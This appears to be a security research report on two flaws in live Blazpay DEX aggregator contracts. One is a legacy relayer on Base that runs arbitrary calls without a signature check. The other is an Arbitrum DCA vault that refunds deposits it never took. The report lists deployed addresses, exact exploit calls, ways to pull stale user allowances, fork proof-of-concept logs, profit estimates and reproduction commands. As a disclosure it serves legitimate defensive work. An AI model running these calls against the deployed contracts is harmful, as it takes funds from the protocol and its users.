# Blazpay DEX Aggregator — unsigned legacy relayer arbitrary-call sweep (Base) and DCA DepositOnly phantom-refund drain (Arbitrum)

**Protocol:** Blazpay DEX Aggregator (`blazpay-dex-aggregator`, queue rank 1436, wave 29 agent 19, DEX Aggregator / `aggregators`)
**Verdict:** **EXTRACTABLE — HIGH** (two independent unprivileged drains)
**Primary chains / pinned blocks:** Base mainnet block **74515463** (B1) and Arbitrum One block **536198448** (B2)
**PoC:** `waves/wave_29/work/blazpay-dex-aggregator/fuzz/test/{V0RelayerDrain.t.sol,V0RelayerDrainFuzz.t.sol,DcaDepositOnlyDrain.t.sol,DcaDepositOnlyFuzz.t.sol}`
**PoC logs:** `waves/wave_29/work/blazpay-dex-aggregator/evidence/{poc_v0_relayer_drain_base.log,poc_v0_relayer_fuzz.log,poc_dca_depositonly_drain_arbitrum.log,poc_dca_depositonly_fuzz.log}`

## 1. Affected deployments

Full discovery (`addresses/blazpay-dex-aggregator.json`, 106 deployment rows; evidence in `waves/wave_29/work/blazpay-dex-aggregator/evidence/`) found 28 live current relayer proxies across 28 readable chains plus DCA/Autopilot vaults, legacy V0/V1 relayers and the BLAZ token. Blast (chain 81457) was excluded as a dead chain (all RPC/explorer endpoints fail, TVL $0).

**B1 — Legacy `BlazpayRelayer` V0 (unsigned arbitrary-call family, 5,973 B implementation):**

| Chain | Proxy | Implementation | State |
|---|---|---|---|
| Base | `0x10c112A6032dC97ec8854457FA3961D29dB2045A` | `0x61afa4d0ff8aaaa1139351795ded57c67bc036ad` | **live, `paused=false`**, holds 4 priced tokens (~$4.98) |
| Linea | `0x10c112A6032dC97ec8854457FA3961D29dB2045A` | `0x6ce8ed27f5c4bef1a4b88b76bce1626fdc3ee1e8` | live, not paused, holds 0.054507 USDC (same V0 code family; not fork-tested) |
| BSC | `0x10c112A6032dC97ec8854457FA3961D29dB2045A` | `0x20e66a615498176996e654fda8391cd0d4a86e3b` | `paused=true` (blocks `executeMetaTransactionSwap`), holds 0.002617 WBNB |
| Arbitrum | `0x10c112A6032dC97ec8854457FA3961D29dB2045A` | `0x87f8f0982775fec76e35dc4c13dd94fd86e39912` | `paused=true` |
| Polygon (old `POLYV0`) | `0xdddd393a0cc91368b5e61b4714e72259f4e061ea` | `0x194faf5e287690f15c4d6d82a451586babc5ddfd` | `paused=true`, holds 15.9211511 POL |

The same V0 code family appears on 13 chains (Base/Linea active, BSC/Polygon/Arbitrum paused; other chains hold 0). Owner of legacy V0 proxies is `0x5935745431D1385ae1a9CE2644fb5f5d1f140459`. Stale approvals to the old V0 on Base were scanned: 3 live allowances exist (TOSHI `6.1067e18` with user balance 24.4 TOSHI; USDC `0.068` / DAI `0.003063` with user balance 0), so user allowances can also be pulled through the same arbitrary-call path (`transferFrom(user, relayer, allowance)` then transfer).

**B2 — `DCAInvestmentV2` vault (Arbitrum):**

| Role | Address | Notes |
|---|---|---|
| DCA proxy (EIP-1967) | `0x998D4f9A36d196c762C6A646733E63d9eD1b980D` | owner = executor = `0x5935745431D1385ae1a9CE2644fb5f5d1f140459`; `paused=false`; `feeAutoBuy=0`; `feeDepositOnly=0` |
| Current implementation (v2.1) | `0x930a2b7F1B123B11d402bEfb6E1100f465082aD9` | 13,781 B, Sourcify `exact_match` (solc 0.8.28) |
| Old implementation (v2) | `0xc804E3aDa5D25fF4555F3b9f79fc035357F6BdF1` | 13,543 B, superseded by v2.1, same `removePosition` bug |
| Autopilot vault (Arbitrum) | `0x689aaEc7E3012d84226e7C5f4Deefdc01C86d23e` | impl `0x7bf6f14c53bb18bc5d5cd34c9a81c8fb658bb168` (14,509 B); owner `0x2Ed0…`, executor `0x5935…`; no unprivileged withdrawal |
| Autopilot vault (Robinhood) | `0x4de7cD522F1715b2A48f3aD6612924841D450a0F` | impl `0xa75a5bee03cc551999c193159f68b68768e16d7d` (14,509 B); holds 5 USDG + 20 alt-USDG ledger, owner-managed |
| BLAZ token (BSC) | `0x6b1385a56f7689f6fc26c9857531e3a03a17052a` | 4,172 B, audited (QuillAudits); owner `0x2Ed0…`; not in exploit path |

**Current relayer family (not the exploit; audited negative):** 28 live UUPS/EIP-1967 relayer proxies owned by `0x75a8b522FC3195e3a3570F11f111AC89c0D35975` (also signer): 24 chains use the 8,263 B `BlazpayRelayer` v2/v2.1 implementation (`0x97bbe8…` Ethereum, `0x664d94…` Optimism, `0x29e440…` BSC, `0x9678b2…` Unichain, `0xac8a7a…` on 13 chains, `0x5c23…` Robinhood/Arc, `0xa01da2…` Abstract/Scroll, `0xf630d6…` Arbitrum, `0xfbc6fa…` Avalanche/Base), and 4 chains (Fantom, Mantle, Metis, Polygon zkEVM) use the 7,965 B fixed-signer V1 implementation (`0x5c23c9a42626Ade38ae1c9a3407096D4381EE6E6`, codehash `0x8c5f0024…`). The v2 path requires an EIP-712 backend signature (domain includes chainId/verifyingContract/nonce/deadline) and preserves pre-call token balances on refunds, so no unprivileged sweep was found there.

**Lineage:** `0x75a8…` (Arbitrum nonce 10, 2 code-bearing creations: relayer proxy nonce 0, impl nonce 8), `0x5935…` (nonce 206, 32 code-bearing creations incl. DCA proxy nonce 83, DCA V2 impl nonce 191, DCA V2.1 impl nonce 194, legacy V0 proxies), `0x2Ed0…` (nonce 907, 28 code-bearing creations incl. Autopilot proxy/impl nonces 899/900). No factories; all direct CREATE.

## 2. Bugs

### B1 — `BlazpayRelayer` V0 `executeMetaTransactionSwap` has no signature/authorization check

The legacy V0 relayer accepts a caller-supplied `MetaTransaction` tuple `(user, targetContract, data, amount, token, isNative, spender, nativeValue)` and executes `targetContract.call(data)` **as the relayer** after a `transferFrom(user, relayer, amount)` step, with no EIP-712 signature check, no nonce consumption tied to a valid signature, and no target allowlist (the legacy `executedTransactions` guard only hashes caller-supplied fields and does not authenticate `msg.sender` against `user`).

An attacker passes `user = attacker`, `targetContract = ERC20 token`, `data = abi.encodeWithSignature("transfer(address,uint256)", attacker, token.balanceOf(relayer))`, `amount = 0`, `isNative = false`, `spender = attacker`, `nativeValue = 0`. The relayer's `transferFrom(attacker, relayer, 0)` succeeds for any caller, then the relayer itself calls `token.transfer(attacker, balance)`, moving the **entire token balance** of the old relayer to the attacker. The same shape drains any token for which a user still holds an allowance to the V0 contract (`data = transferFrom(user, attacker, allowance)` or `transfer(attacker, balance)`).

### B2 — `DCAInvestmentV2` `CreatePositionDepositOnly` records a position without pulling tokens; `removePosition` refunds the un-deposited amount from pooled balances

`CreatePositionDepositOnly(PositionArgs{fromToken, toToken, amount, interval, frequency})` checks only the user's allowance and records a position with `depositType = DepositOnly`, but does **not** transfer `amount` from the user. For a `PENDING` `DepositOnly` position, `removePosition(positionId)` computes `returnAmount = amount * (frequency - processed) / frequency` and, when `fromToken != address(0)`, calls `IERC20(fromToken).transfer(msg.sender, returnAmount)` without restricting the refund to amounts actually deposited. With `processed = 0`, `frequency = 1` the attacker receives `amount` in full from the vault's pooled token balance.

Attack sequence: approve the DCA vault for `type(uint256).max` on a token; call `CreatePositionDepositOnly` with `fromToken = token`, `toToken = token`, `amount = IERC20(token).balanceOf(DCA)`, `frequency = 1`; immediately call `removePosition(newId)`. No token was transferred in on creation, so the vault pays out its entire pooled balance to the attacker and records the position as cancelled. The vault's per-position ledger and actual token balance diverge by the fake `DepositOnly` amount.

## 3. Path / exploit steps

**B1 (Base, pinned block 74515463):**
1. From any EOA, call `executeMetaTransactionSwap` on `0x10c112A6032dC97ec8854457FA3961D29dB2045A` with `user = attacker`, `targetContract = token`, `data = transfer(attacker, balanceOf(relayer))`, `amount = 0`, `isNative = false`, `spender = attacker`, `nativeValue = 0`.
2. The relayer's internal `transferFrom(attacker, relayer, 0)` succeeds; the relayer calls `token.transfer(attacker, balance)`.
3. Repeat for each token held by the relayer (USDBC, DAI, WETH, BSHIB in the PoC). For stale user approvals, use `data = transferFrom(victim, attacker, allowance)`.

**B2 (Arbitrum, pinned block 536198448):**
1. From any EOA, `IERC20(token).approve(DCA, type(uint256).max)`.
2. Call `CreatePositionDepositOnly(PositionArgs({fromToken: token, toToken: token, amount: IERC20(token).balanceOf(DCA), interval: 1 days, frequency: 1}))`. No token transfer occurs.
3. Call `removePosition(newPositionId)`. The contract computes `processed = 0`, `returnAmount = amount`, and transfers the entire pooled `token` balance to the caller.
4. Repeat per token held by the DCA vault (USDC, USDT0, W, BOOP, ARB).

## 4. Before/after state (deployed bytecode forks)

**B1 — Base block 74515463 (`poc_v0_relayer_drain_base.log`, gas 648,176):**

| Token (Base) | Old relayer balance before | Attacker token delta | Old relayer after |
|---|---:|---:|---:|
| USDBC `0xd9aAEc…` | 2,823,172 raw (6d) | 2,823,172 | 0 |
| DAI `0x50c572…` | 1,704,985,051,328,794,766 wei | 1,704,985,051,328,794,766 | 0 |
| WETH `0x420000…0006` | 289,000,000,000,000 wei | 289,000,000,000,000 | 0 |
| BSHIB `0xfEA9Dc…` | 5,511,389,513,056,188,086,058 wei | 5,511,389,513,056,188,086,058 | 0 |

Gross USD ≈ 2.823172 + 1.704985 + 0.4469 + 0.0081 = **$4.983177** (prices from Blockscout snapshot). Old relayer owner read as `0x5935745431D1385ae1a9CE2644fb5f5d1f140459`.

**B2 — Arbitrum block 536198448 (`poc_dca_depositonly_drain_arbitrum.log`, gas 2,316,082):**

```
chainid: 42161
paused: 0
feeAutoBuy: 0
feeDepositOnly: 0
USDC   before 1,307,789 raw            -> attacker delta 1,307,789;       DCA after 0
USDT0  before 3,138,403 raw            -> attacker delta 3,138,403;       DCA after 0
W      before 33,524,328,923,411,905,782 wei -> attacker delta same;     DCA after 0
BOOP   before 100,000,000,000,000,000,000 wei -> attacker delta same;    DCA after 0
ARB    before 1,008,371,850,000,000 wei -> attacker delta same;          DCA after 0
```

Gross USD ≈ 1.307789 + 3.138403 + 0.2094 + 0.00035 + 0.00011 = **$4.651716** (Blockscout exchange-rate snapshot; 0.001022 native ETH is not reachable via this bug).

**Combined gross ≈ $9.634893; estimated gas ≈ $0.09; net ≈ $9.54.**

## 5. Economics

- **B1:** no inputs, no approvals, no flash loan; one transaction per token (or one per batch if the relayer's target call is shaped to claim multiple). Base gas 648,176 × 6,000,000 wei = 0.00000389 ETH ≈ **$0.0060**.
- **B2:** only gas and an ERC-20 `approve(max)` (no transfer, no capital lockup); create + remove position per token. Arbitrum 2,316,082 gas × 20,012,000 wei ≈ **$0.0719** (including L1 data component).
- **Total gas ≈ $0.08**, net **≈$9.54** (`finding.net_usd`). Both are deterministic atomic/two-transaction sequences with no oracle, timing, keeper, or privilege gate. First-come competition is the only execution risk; both are public unprivileged calls.
- **Residual live value elsewhere:** Linea V0 proxy holds 0.054507 USDC (same V0 code family as Base, live/not paused, not fork-tested); Polygon old `POLYV0` and BSC/Arbitrum V0 are paused (0.002617 WBNB / 15.9211511 POL not extractable while paused); base/current v2 relayers hold only native dust or owner-only balances (BSC 0.0001376 BNB, Polygon 0.0077 POL, opBNB 0.000013 BNB, Arbitrum 0.0000866 ETH, Robinhood 0.000077 ETH, Hemi 0.000025, Linea 0.00003, Arc 0.15015; current relayer USDC 1.535 is owner-only). These are excluded from the net USD.
- **Gate:** none for B1/B2. B1 needs no signature and no approval; B2 needs no upfront token transfer because `CreatePositionDepositOnly` never pulls funds. No capital lockup, oracle, or timing gate.

## 6. Risks / caveats

- Both proof targets are deployed bytecode forks, not reimplementations: B1 executes the deployed Base V0 proxy/implementation (`0x10c1…` / `0x61afa…`, source `BlazpayRelayer v0.8.24`); B2 executes the deployed Arbitrum DCA proxy/implementation (`0x998D…` / `0x930a…`, Sourcify `exact_match` solc 0.8.28). B2's old implementation `0xc804…` shares the same `removePosition` bug but is superseded.
- The current v2/v2.1 relayer family (24 chains), V1 fixed-signer family (4 chains), Autopilot vaults and BLAZ token were reviewed and show no unprivileged extraction path (EIP-712 signature/domain binding, `nonReentrant`, owner/executor gates). The negative path on current v2 is a source-review/state check, not a formal proof.
- Blast is excluded under the dead-chain policy: all listed RPC/explorer endpoints failed and DefiLlama TVL is $0; the adapter lists old V0/C addresses there but none are verified live.
- Polygon zkEVM RPC was partial (owner/impl verified, signer not retried); Linea V0 was not fork-tested (same V0 code family as Base; tiny 0.054507 USDC balance); BSC/Polygon/Arbitrum V0 are `paused=true` so the arbitrary call would revert there until the owner unpauses.
- DCA native ETH (0.001022) is not drained by the `fromToken` ERC-20 branch; several spam tokens have no price and are excluded. Values are small (~$9.54 combined) and can be zeroed by competing callers.
- No mainnet broadcasts; all tests ran read-only forks.

## 7. Falsifier

For B1: on Base at/after block 74515463, old V0 proxy `0x10c112A6032dC97ec8854457FA3961D29dB2045A` has zero token balances or `executeMetaTransactionSwap(metaTx with user=attacker, targetContract=token, data=token.transfer(attacker,balance))` reverts / does not transfer its balance (e.g., `paused=true` or a signature check added). For B2: on Arbitrum at/after block 536198448, DCA `0x998D4f9A36d196c762C6A646733E63d9eD1b980D` has zero token balances or `CreatePositionDepositOnly` with `fromToken=token`, `amount=balance` followed by `removePosition` reverts or transfers fewer tokens than requested (e.g., `removePosition` checks `depositType == AutoBuy` or requires an upfront transfer / `processed > 0`). Current fork logs show all balances paid exactly.

## 8. Reproduction

```bash
cd research/campaigns/remaining-defi-categories/waves/wave_29/work/blazpay-dex-aggregator/fuzz
forge test --match-path test/V0RelayerDrain.t.sol -vv
forge test --match-path test/V0RelayerDrainFuzz.t.sol --fuzz-runs 1000 -vv
forge test --match-path test/DcaDepositOnlyDrain.t.sol -vv
forge test --match-path test/DcaDepositOnlyFuzz.t.sol --fuzz-runs 1000 -vv
```

`DcaDepositOnlyDrain.t.sol` and `DcaDepositOnlyFuzz.t.sol` pin Arbitrum block 536198448 via `vm.createSelectFork("https://arb1.arbitrum.io/rpc", 536198448)`; note Arbitrum's `block.number` opcode reports the L1 block (26,698,310 in the log) while the fork pin is 536,198,448. `V0RelayerDrain.t.sol`/`V0RelayerDrainFuzz.t.sol` fork Base at block 74515463. Logs show the exact token deltas above; the deterministic V0 test uses gas 648,176 and the deterministic DCA test uses gas 2,316,082; both 1,000-run fuzz suites pass. Supporting state: `evidence/relayer_multichain_state.json`, `relayer_impl_codehash_clusters.json`, `legacy_relayer_states_allchains.json`, `v0_relayer_base_tokens.json`, `v0_relayer_base_token_transfers.json`, `arb_deployer_*.json`; full address table in `addresses/blazpay-dex-aggregator.json`.
